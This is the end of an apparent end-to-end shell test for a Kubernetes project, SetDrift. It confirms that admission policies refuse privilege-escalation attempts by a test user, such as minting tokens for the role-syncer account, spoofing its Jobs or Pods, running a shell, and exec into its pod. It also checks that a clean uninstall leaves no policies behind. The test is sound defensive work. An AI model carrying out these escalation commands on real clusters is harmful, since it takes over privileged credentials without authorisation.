owned=",\"ownerReferences\":[{\"apiVersion\":\"batch/v1\",\"kind\":\"CronJob\",\"name\":\"setdrift-agent-roles\",\"uid\":\"$uid\",\"controller\":true}]"
refused setdrift-agent-tokens "a token for the role syncer" "${m[@]}" create token setdrift-agent-roles
refused setdrift-agent-tokens "a Job of mallory's as the role syncer" "${m[@]}" create -f - <<<"$(sync_job steal "" "$image" '["sync-roles","--release=setdrift-agent"]')"
refused setdrift-agent-tokens "a Job of mallory's as the role syncer, owned by its CronJob, under another name" "${m[@]}" create -f - <<<"$(sync_job steal "$owned" "$image" '["sync-roles","--release=setdrift-agent"]')"
# --release names the role the syncer writes, so it's pinned; what an opt-in grants is bounded by the role syncer's own policy instead, test/e2e/rolesync.sh checks it
refused setdrift-agent-tokens "a run by hand that writes another release's role" "${m[@]}" create -f - <<<"$(sync_job setdrift-agent-roles-steal "$owned" "$image" '["sync-roles","--release=acme"]')"
refused setdrift-agent-tokens "a run by hand with a command of its own" "${m[@]}" create -f - <<<"$(sync_job setdrift-agent-roles-steal "$owned" "$image" '["--release=setdrift-agent","sh"]')"
refused setdrift-agent-tokens "a run by hand of another image" "${m[@]}" create -f - <<<"$(sync_job setdrift-agent-roles-steal "$owned" "busybox:1.36" '["sync-roles"]')"
refused setdrift-agent-tokens "a Pod as the role syncer" "${m[@]}" run steal --image="$image" --overrides='{"spec":{"serviceAccountName":"setdrift-agent-roles"}}' -- sync-roles
refused setdrift-agent-tokens "the agent's argument sync-roles in the agent's Deployment" patch setdrift-agent "$(arg_patch sync-roles)"
refused setdrift-agent-exec "exec in the role syncer's pod $syncpod" connect "$syncpod" "exec?command=true&stdout=true"
refused setdrift-agent-exec "attach to the role syncer's pod $syncpod" connect "$syncpod" "attach?stdout=true"
allowed "mallory runs a Job of her own" "${m[@]}" create job own-job --image=busybox:1.36 -- true
allowed "uninstall with the role syncer" helm uninstall setdrift-agent -n "$ns" --wait --timeout 170s
left=$(kubectl get validatingadmissionpolicy,validatingadmissionpolicybinding,clusterrole -o name | grep -c setdrift-agent || true)
[ "$left" = 0 ] && pass "uninstall leaves no policy or role" || fail "uninstall left $left policies or roles"

echo "accesspolicies: $fails failed"
[ "$fails" = 0 ]
e2e_done=1

# Copyright The SetDrift Authors
# SPDX-License-Identifier: Apache-2.0
